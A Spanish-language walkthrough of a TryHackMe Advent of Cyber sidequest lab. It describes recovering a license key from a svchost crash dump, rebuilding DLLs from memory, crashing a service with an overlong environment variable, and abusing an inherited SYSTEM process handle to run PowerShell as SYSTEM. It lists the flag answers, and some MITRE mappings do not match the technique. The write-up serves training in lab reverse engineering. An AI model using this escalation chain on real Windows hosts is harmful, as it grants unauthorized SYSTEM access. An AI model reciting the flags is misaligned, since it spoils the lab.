# Hand-Me-Down

| **Dificultad** | Medium | **Tipo** | Sidequest (Windows Reverse Engineering) | **Slug** | `sq4-hand-me-down-t18` | | **Link** | [TryHackMe](https://tryhackme.com/room/sq4-hand-me-down-t18) | | **Sección** | Advent of Cyber Tryhackme / Sidequest | | **Fuente** | texto oficial THM + guía PT-BR de RenatoCDM + anotaciones propias | | **Componentes** | Windows / Minidump / DLL recuperada de memoria / Inyección de entorno / Handle heredado / Escalada a SYSTEM | | **Impacto** | Sidequest 4 del AoC 2026: recuperar la clave de licencia de un crash dump, reconstruir una DLL de memoria, activar el modo depuración y explotar un handle privilegiado heredado por TimberlineHealthTray.exe para obtener SYSTEM |

> **Icono de la sala:** no se pudo descargar el icono oficial durante la preparación (la página de la sala devolvió errores 500/checkpoint en las fuentes consultadas). No se inventa una URL; se deja constancia para añadirlo cuando esté disponible.

---

**Contexto:** El servicio de salud del dispositivo `TimberlineDHS` ejecuta una DLL (`TimberlineHealthCore`) dentro de `svchost.exe` como LocalSystem. Un crash dump contiene la clave de licencia (primer flag) y la DLL del servicio. Al crear `TDHADEBUG.log`, el servicio carga `TimberlineHealthExt.dll` y lanza el aplicativo de bandeja `TimberlineHealthTray.exe /debug`, que hereda un handle con acceso total al proceso SYSTEM. Ese handle permite lanzar un proceso hijo con el padre SYSTEM y leer la flag de administrador.

> **Nota sobre la flag de root:** las fuentes públicas presentan el valor de root como `THM{4_d00r_k3pt_0p3n_f0r_y...}` (truncado en todas las guías consultadas). Debe leerse el valor completo de tu propia instancia de la sala.

---

## Solucionario

### Sidequest 4: Hand-Me-Down

**Explicación:** Se accede por RDP a la Lab Machine como `testuser`, se localiza el dump más reciente de `svchost.exe` en `C:\ProgramData\Timberline Systems\Device Health\crashdumps` y se recupera la clave de licencia con `strings`. Luego se reconstruyen de memoria las DLL `TimberlineHealthCore` y `TimberlineHealthExt`, se confirma el desbordamiento por `TDHA_ASSET_TAG` y el gatillo `TDHADEBUG.log`. Tras crear el archivo de depuración y forzar un nuevo dump, se analiza `TimberlineHealthExt.dll`: `ExtStartSession` abre el propio proceso SYSTEM con `OpenProcess`, marca el handle como heredable con `SetHandleInformation` y lanza `TimberlineHealthTray.exe /debug` con `CreateProcessAsUserW` y `bInheritHandles=TRUE`. El auxiliar `sq4_parent.exe` enumera los handles de la bandeja, duplica el heredado e inicia un proceso hijo con el proceso SYSTEM como padre mediante `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS`. El script `sq4_root.ps1` confirma la identidad `nt authority\system` y lee la flag.

#### 1. Acceder a la máquina y localizar el dump

```bash
mkdir -p ~/sq4-hand-me-down
cd ~/sq4-hand-me-down
export TARGET='IP_DE_LA_LAB_MACHINE'
nmap -Pn -sV -p 3389 "$TARGET"
```

Conéctate por RDP con la cuenta `testuser` y la contraseña proporcionada por la sala, compartiendo la carpeta de trabajo:

```bash
xfreerdp3 /v:"$TARGET" /u:testuser /cert:tofu \
  /dynamic-resolution /drive:sq4,"$PWD"
```

Dentro de la VM Windows, abre PowerShell como `testuser`:

```powershell
whoami
$dumpDir = 'C:\ProgramData\Timberline Systems\Device Health\crashdumps'
Get-ChildItem -LiteralPath $dumpDir |
    Sort-Object LastWriteTime -Descending |
    Select-Object Name,Length,LastWriteTime
```

Copia el dump más reciente a la carpeta redireccionada:

```powershell
$initial = Get-ChildItem -LiteralPath $dumpDir -Filter 'svchost.exe.*.dmp' |
    Sort-Object LastWriteTime -Descending |
    Select-Object -First 1
Copy-Item -LiteralPath $initial.FullName -Destination '\\tsclient\sq4\dump-inicial.dmp'
```

#### 2. Recuperar la clave de licencia (primer flag)

En Kali, busca la variable de entorno con la clave de licencia en el dump:

```bash
file dump-inicial.dmp
strings -a -el dump-inicial.dmp | grep 'TDHA_LICENCE_KEY='
```

El valor después de `TDHA_LICENCE_KEY=` es la primera prueba. Inserta solo el valor de la clave, sin el nombre de la variable, en la pregunta correspondiente de la sala.

> Respuesta pregunta 1 (clave de licencia): `THM{cr4sh_dump5_n3v3r_f0rg3t}`

#### 3. Reconstruir el módulo principal e identificar el gatillo

Copia los cinco archivos auxiliares (`sq4_modules.py`, `sq4_recover.py`, `sq4_fix_pe.py`, `sq4_parent.c`, `sq4_root.ps1`) a tu directorio de trabajo. En Kali:

```bash
python3 sq4_modules.py dump-inicial.dmp TimberlineHealthCore
read CORE_BASE CORE_SIZE _ < <(
  python3 sq4_modules.py dump-inicial.dmp TimberlineHealthCore | tail -n 1
)
python3 sq4_recover.py dump-inicial.dmp \
  "$CORE_BASE" "$CORE_SIZE" TimberlineHealthCore.memory.bin
python3 sq4_fix_pe.py \
  TimberlineHealthCore.memory.bin TimberlineHealthCore.recovered.dll
file TimberlineHealthCore.recovered.dll
```

Confirma las referencias relevantes:

```bash
rabin2 -zz TimberlineHealthCore.recovered.dll |
  grep -E 'TDHA_ASSET_TAG|TDHADEBUG|TimberlineHealthExt|TimberlineHealthTray'
rabin2 -i TimberlineHealthCore.recovered.dll |
  grep -E 'CreateEnvironmentBlock|lstrcpyW|LoadLibraryW|PathAppendW'
```

El servicio `TimberlineDHS` carga esta DLL en un `svchost.exe` ejecutado como LocalSystem. La rutina lee el entorno del usuario y copia `TDHA_ASSET_TAG` sin verificar la longitud a un buffer de 64 caracteres UTF-16. Una entrada larga hace fallar al servicio y crea otro dump. Existe además una verificación de la existencia de `C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log`. Cuando ese archivo existe, el servicio carga `TimberlineHealthExt.dll` de la carpeta protegida del agente e inicia el aplicativo de bandeja en modo depuración.

Para auditar en un desmontador:

```bash
r2 -A TimberlineHealthCore.recovered.dll
```

Busca referencias a `TDHA_ASSET_TAG` y `TDHADEBUG.log` con `iz` y `axt`, y examina las funciones con `pdf`. Los enderezos virtuales pueden cambiar entre instancias por ASLR.

#### 4. Activar la extensión y obtener un dump con ella cargada

En la VM Windows, el directorio `logs` permite que `testuser` cree archivos. Crea el archivo que activa el modo depuración:

```powershell
$debugLog = 'C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log'
if (-not (Test-Path -LiteralPath $debugLog)) {
    New-Item -ItemType File -Path $debugLog | Out-Null
}
Get-Item -LiteralPath $debugLog | Select-Object FullName,Length
```

Para confirmar que la extensión fue cargada, genera un nuevo dump con la variable de entorno vulnerable. Define 80 caracteres `A` en el entorno del usuario y espera la próxima ejecución del servicio:

```powershell
[Environment]::SetEnvironmentVariable('TDHA_ASSET_TAG', ('A' * 80), 'User')
Get-ChildItem -LiteralPath $dumpDir -Filter 'svchost.exe.*.dmp' |
    Sort-Object LastWriteTime -Descending |
    Select-Object Name,Length,LastWriteTime
```

Cuando aparezca un dump con fecha posterior a la creación de `TDHADEBUG.log`, remueve la variable para cesar las fallas repetidas del servicio. Copia el nuevo dump a Kali:

```powershell
[Environment]::SetEnvironmentVariable('TDHA_ASSET_TAG', $null, 'User')
$latest = Get-ChildItem -LiteralPath $dumpDir -Filter 'svchost.exe.*.dmp' |
    Sort-Object LastWriteTime -Descending |
    Select-Object -First 1
Copy-Item -LiteralPath $latest.FullName -Destination '\\tsclient\sq4\dump-debug.dmp'
```

Si el dump nuevo no aparece tras el próximo ciclo, cierra y vuelve a abrir la sesión RDP para actualizar el entorno del usuario y confíra nuevamente la carpeta.

#### 5. Analizar la herencia de handle

En Kali, localiza `TimberlineHealthExt.dll` en el segundo dump y reconstruye su imagen:

```bash
python3 sq4_modules.py dump-debug.dmp TimberlineHealthExt
read EXT_BASE EXT_SIZE _ < <(
  python3 sq4_modules.py dump-debug.dmp TimberlineHealthExt | tail -n 1
)
python3 sq4_recover.py dump-debug.dmp \
  "$EXT_BASE" "$EXT_SIZE" TimberlineHealthExt.memory.bin
python3 sq4_fix_pe.py \
  TimberlineHealthExt.memory.bin TimberlineHealthExt.recovered.dll
rabin2 -E TimberlineHealthExt.recovered.dll
rabin2 -i TimberlineHealthExt.recovered.dll |
  grep -E 'OpenProcess|SetHandleInformation|CreateProcessAsUserW'
```

La función exportada `ExtStartSession` abre el propio proceso SYSTEM con `OpenProcess(PROCESS_ALL_ACCESS, TRUE, GetCurrentProcessId())`. Luego marca ese handle como heredable con `SetHandleInformation(..., HANDLE_FLAG_INHERIT, HANDLE_FLAG_INHERIT)`. Por último, llama `CreateProcessAsUserW` con el token de `testuser`, el comando `TimberlineHealthTray.exe /debug` y `bInheritHandles=TRUE`.

El proceso de bandeja continúa siendo de `testuser`, pero hereda un handle con acceso total al `svchost.exe` del servicio. Esa es la falla de escalación. El programa auxiliar `sq4_parent.c` enumera los handles del proceso de bandeja, duplica el handle heredado e informa ese proceso SYSTEM como padre de un nuevo PowerShell mediante `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS`. El hijo recibe el token SYSTEM; la identidad debe confirmarse antes de confiar en la prueba final.

#### 6. Compilar el auxiliar y ejecutar la colección como SYSTEM

Compila el programa en Kali con MinGW-w64:

```bash
x86_64-w64-mingw32-gcc -O2 -s \
  -o sq4_parent.exe sq4_parent.c
file sq4_parent.exe
```

Los archivos `sq4_parent.exe` y `sq4_root.ps1` están ahora en la carpeta redireccionada. Copiálos a una carpeta del usuario Windows:

```powershell
Copy-Item -LiteralPath '\\tsclient\sq4\sq4_parent.exe' -Destination "$env:USERPROFILE\Downloads\sq4_parent.exe"
Copy-Item -LiteralPath '\\tsclient\sq4\sq4_root.ps1' -Destination "$env:USERPROFILE\Downloads\sq4_root.ps1"
```

Identifica la instancia de `TimberlineHealthTray.exe` iniciada después del gatillo de depuración. En general, es la más reciente:

```powershell
Get-Process -Name TimberlineHealthTray |
    Sort-Object StartTime -Descending |
    Select-Object Id,StartTime,Path
$tray = Get-Process -Name TimberlineHealthTray |
    Sort-Object StartTime -Descending |
    Select-Object -First 1
$tray.Id
```

Ejecuta el auxiliar apuntando al PID del aplicativo de bandeja y al script de colección:

```powershell
& "$env:USERPROFILE\Downloads\sq4_parent.exe" $tray.Id "$env:USERPROFILE\Downloads\sq4_root.ps1"
```

El programa debe mostrar un handle candidato con acceso al `svchost.exe` y la creación de un proceso hijo. Los PIDs y el valor del handle varían. El script `sq4_root.ps1` graba `IDENTITY=...`, `FILE=...` y `FLAG=...` en `C:\Users\testuser\Desktop\sq4_root_result.txt`. Lee el archivo y confía la identidad y el origen de la prueba:

```powershell
Get-Content -LiteralPath "$env:USERPROFILE\Desktop\sq4_root_result.txt"
```

El resultado esperado identifica `nt authority\system` y el archivo `C:\Users\Administrator\Desktop\flag.txt`. Envía a la segunda pregunta solo el valor que aparece después de `FLAG=`.

> **Nota:** la flag completa de root aparece truncada en las fuentes públicas como `THM{4_d00r_k3pt_0p3n_f0r_y...}`; lee el valor exacto de tu propia instancia.

> Respuesta pregunta 2 (root flag): `THM{4_d00r_k3pt_0p3n_f0r_y...}` (truncado en fuentes públicas; ver tu instancia)

---

| # | Pregunta | Respuesta |
| --- | --- | --- |
| 1 | What is the monitoring agent's licence key? | `THM{cr4sh_dump5_n3v3r_f0rg3t}` |
| 2 | What is the root flag? | `THM{4_d00r_k3pt_0p3n_f0r_y...}` (ver tu instancia) |

---

**Metodología:**

1. Acceder por RDP como `testuser` y localizar el dump más reciente de `svchost.exe` en `\crashdumps`
2. Extraer `TDHA_LICENCE_KEY=` con `strings -a -el` (primer flag)
3. Reconstruir `TimberlineHealthCore` desde el minidump con `sq4_modules.py`, `sq4_recover.py` y `sq4_fix_pe.py`
4. Confirmar referencias a `TDHA_ASSET_TAG`, `TDHADEBUG.log`, `TimberlineHealthExt` y `TimberlineHealthTray`
5. Crear `TDHADEBUG.log` para activar el modo depuración y forzar un nuevo dump
6. Reconstruir `TimberlineHealthExt.dll` y confirmar `ExtStartSession` + `OpenProcess` + `SetHandleInformation` + `CreateProcessAsUserW`
7. Compilar `sq4_parent.exe` y ejecutarlo contra el PID de `TimberlineHealthTray.exe` con `sq4_root.ps1`
8. Leer `sq4_root_result.txt` y confirmar identidad `nt authority\system` + flag de administrador

Scripts de apoyo (en `scripts/`): `sq4_modules.py`, `sq4_recover.py`, `sq4_fix_pe.py`, `sq4_parent.c`, `sq4_root.ps1`.

**Learning chain:** RDP como `testuser` → crash dump `svchost.exe` → `TDHA_LICENCE_KEY` (flag 1) → reconstruir DLL de memoria → `TDHADEBUG.log` activa `TimberlineHealthExt` → `ExtStartSession` abre handle SYSTEM heredable → `TimberlineHealthTray.exe /debug` hereda handle → `sq4_parent.exe` duplica handle y lanza proceso con padre SYSTEM → `sq4_root.ps1` lee flag root (flag 2)

**Lección:** *Las variables de entorno de usuario copiadas sin verificar longitud en un servicio de sistema provocan desbordamiento de buffer y caída controlada. Un archivo marcador (`TDHADEBUG.log`) que habilita carga de DLL y ejecución de un aplicativo con handles heredados expone una vía directa a SYSTEM. Copiar handles privilegiados entre procesos y usarlos como padre de nuevos procesos equivale a una escalada completa de privilegios. Validar longitudes de entrada, no escribir marcadores depuración en directorios escribibles por el usuario y evitar herencia de handles con `PROCESS_ALL_ACCESS` mitigan esta cadena.*

**MITRE ATT&CK:**

- T1552.001 - Unsecured Credentials: Credentials In Files
- T1068 - Exploitation for Privilege Escalation
- T1059.001 - Command and Scripting Interpreter: PowerShell
- T1053.005 - Scheduled Task/Job
- T1548.003 - Abuse Elevation Control Mechanism: Sudo and Unix Shell Configuration Modification
- T1055 - Process Injection

**Fuente:** [TryHackMe - Hand-Me-Down](https://tryhackme.com/room/sq4-hand-me-down-t18) · [Guía PT-BR de RenatoCDM](https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/main/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-04-hand-me-down.md)

---

## ?? Descargo de Responsabilidad (Disclaimer)

Este contenido se presenta exclusivamente con fines académicos y educativos.

**Sin Afiliación:** Este espacio no posee ninguna alianza, asociación, patrocinio ni vinculación oficial con TryHackMe.
**Veracidad de los Datos:** La información aquí contenida tiene un propósito ilustrativo y formativo. Los datos, políticas, precios o características de los servicios mencionados pueden variar y no son decididos por TryHackMe en este contexto.
**Referencia Oficial:** Para obtener información precisa, oficial y actualizada, se recomienda encarecidamente visitar el sitio web oficial de TryHackMe (https://tryhackme.com).
**Uso ético:** No fomentamos ni nos responsabilizamos por el uso indebido de esta información fuera de fines educativos o profesionales legítimos.
